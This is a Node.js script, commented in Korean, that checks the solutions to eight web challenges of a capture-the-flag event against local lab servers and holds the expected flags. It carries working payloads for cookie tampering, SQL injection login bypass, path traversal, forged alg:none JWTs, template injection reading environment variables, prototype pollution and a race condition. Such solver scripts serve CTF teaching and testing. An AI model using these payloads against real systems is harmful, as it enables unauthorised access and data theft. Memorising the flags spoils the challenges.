'use strict';
// 전체 챌린지 익스플로잇 검증 스크립트
const http   = require('http');
const crypto = require('crypto');

let pass = 0, fail = 0;

function req(method, path, port, opts = {}) {
  return new Promise((resolve, reject) => {
    const options = {
      hostname: 'localhost', port, path, method,
      headers: { ...(opts.headers || {}) },
    };
    if (opts.body) {
      options.headers['Content-Type'] = opts.ct || 'application/x-www-form-urlencoded';
      options.headers['Content-Length'] = Buffer.byteLength(opts.body);
    }
    const r = http.request(options, res => {
      let body = '';
      res.on('data', c => body += c);
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
    });
    r.on('error', reject);
    if (opts.body) r.write(opts.body);
    r.end();
  });
}

function b64url(s) {
  return Buffer.from(s).toString('base64')
    .replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
}

function check(name, flag, expected) {
  if (flag && flag.includes(expected.replace(/^(KYISEC|FLAG)\{/, '').replace('}',''))) {
    console.log(`  ✅ ${name}: ${flag}`);
    pass++;
  } else {
    console.log(`  ❌ ${name}: 획득 실패 (got: ${flag ?? 'null'})`);
    fail++;
  }
}

async function main() {
  console.log('\n====================================================');
  console.log('  KonYang CTF — 전체 챌린지 익스플로잇 검증');
  console.log('====================================================\n');

  /* ── Web-01: 소스코드 탐색 ── */
  console.log('[Web-01] 소스코드 탐색 (HTML 주석)');
  try {
    const r = await req('GET', '/', 3001);
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-01', flag, 'FLAG{h1dd3n_1n_pl41n_s1ght_s0urc3_c0d3}');
  } catch(e) { console.log(`  ❌ Web-01 연결 실패: ${e.message}`); fail++; }

  /* ── Web-02: 쿠키 조작 ── */
  console.log('[Web-02] 쿠키 조작 (role=admin)');
  try {
    const r = await req('GET', '/flag', 3002, { headers: { cookie: 'role=admin' } });
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-02', flag, 'FLAG{c00k13_m0n5t3r_4dm1n_4cc355}');
  } catch(e) { console.log(`  ❌ Web-02 연결 실패: ${e.message}`); fail++; }

  /* ── Web-03: SQL 인젝션 ── */
  console.log("[Web-03] SQL 인젝션 (admin'--)");
  try {
    const body = "username=admin'--&password=anything";
    const r = await req('POST', '/login', 3003, { body });
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-03', flag, 'FLAG{sql_1nj3ct10n_adm1n_byp4ss_3z}');
  } catch(e) { console.log(`  ❌ Web-03 연결 실패: ${e.message}`); fail++; }

  /* ── Web-04: 경로 탐색 ── */
  console.log('[Web-04] 경로 탐색 (../secret/flag.txt)');
  try {
    const r = await req('GET', '/read?file=../secret/flag.txt', 3004);
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-04', flag, 'FLAG{p4th_trav3rs4l_f1l3_r34d_success}');
  } catch(e) { console.log(`  ❌ Web-04 연결 실패: ${e.message}`); fail++; }

  /* ── Web-05: JWT alg:none ── */
  console.log('[Web-05] JWT alg:none 위조');
  try {
    // 게스트 토큰 발급
    const t1 = await req('GET', '/token', 3005);
    // alg:none + role:admin 으로 위조
    const header  = b64url(JSON.stringify({ alg: 'none', typ: 'JWT' }));
    const payload = b64url(JSON.stringify({ role: 'admin', iat: Math.floor(Date.now()/1000) }));
    const fakeJwt = `${header}.${payload}.`;
    const r = await req('GET', '/flag', 3005, { headers: { cookie: `token=${fakeJwt}` } });
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-05', flag, 'FLAG{jwt_4lg_n0n3_byp455_pwn3d}');
  } catch(e) { console.log(`  ❌ Web-05 연결 실패: ${e.message}`); fail++; }

  /* ── Web-06: SSTI ── */
  console.log('[Web-06] SSTI (constructor.constructor)');
  try {
    const payload = encodeURIComponent("{{constructor.constructor('return process.env.WEB06_FLAG')()}}");
    const body = `name=${payload}&title=t&dept=&email=&motto=`;
    const r = await req('POST', '/preview', 3006, { body });
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-06', flag, 'FLAG{5STI_c0nstr0ct0r_1nj3ct10n_p0wn3d}');
  } catch(e) { console.log(`  ❌ Web-06 연결 실패: ${e.message}`); fail++; }

  /* ── Web-07: Prototype Pollution ── */
  console.log('[Web-07] Prototype Pollution (__proto__)');
  try {
    // '__proto__' 는 JS 객체 리터럴에서 프로토타입 세터로 동작하므로
    // JSON.stringify 하면 {} 가 됨 → 문자열로 직접 작성해야 함
    await req('POST', '/api/profile', 3007, {
      body: '{"__proto__":{"isAdmin":true}}',
      ct: 'application/json',
    });
    const r = await req('GET', '/admin', 3007);
    const flag = r.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-07', flag, 'FLAG{pr0t0typ3_p0llut10n_0wn3d_n0d3js}');
  } catch(e) { console.log(`  ❌ Web-07 연결 실패: ${e.message}`); fail++; }

  /* ── Web-08: Race Condition ── */
  console.log('[Web-08] Race Condition (동시 8개 /bonus)');
  try {
    // 세션 발급
    const init = await req('GET', '/', 3008);
    const sid  = (init.headers['set-cookie'] || []).join('').match(/sid=([a-f0-9]+)/)?.[1];
    if (!sid) throw new Error('sid 쿠키 없음');
    // 동시 8개 보너스 요청
    await Promise.all(Array(8).fill(0).map(() =>
      req('POST', '/bonus', 3008, { headers: { cookie: `sid=${sid}` }, body: '' })
    ));
    // FLAG 구매
    const buy = await req('POST', '/buy', 3008, { headers: { cookie: `sid=${sid}` }, body: '' });
    const flag = buy.body.match(/FLAG\{[^}]+\}/)?.[0];
    check('Web-08', flag, 'FLAG{r4c3_c0nd1t10n_t0ctt0u_d0ubl3_sp3nd}');
  } catch(e) { console.log(`  ❌ Web-08 연결 실패: ${e.message}`); fail++; }

  /* ── 결과 요약 ── */
  console.log('\n====================================================');
  console.log(`  결과: ${pass}개 성공 / ${fail}개 실패 / 총 8개`);
  console.log('====================================================\n');
  process.exit(fail > 0 ? 1 : 0);
}

main().catch(e => { console.error(e); process.exit(1); });
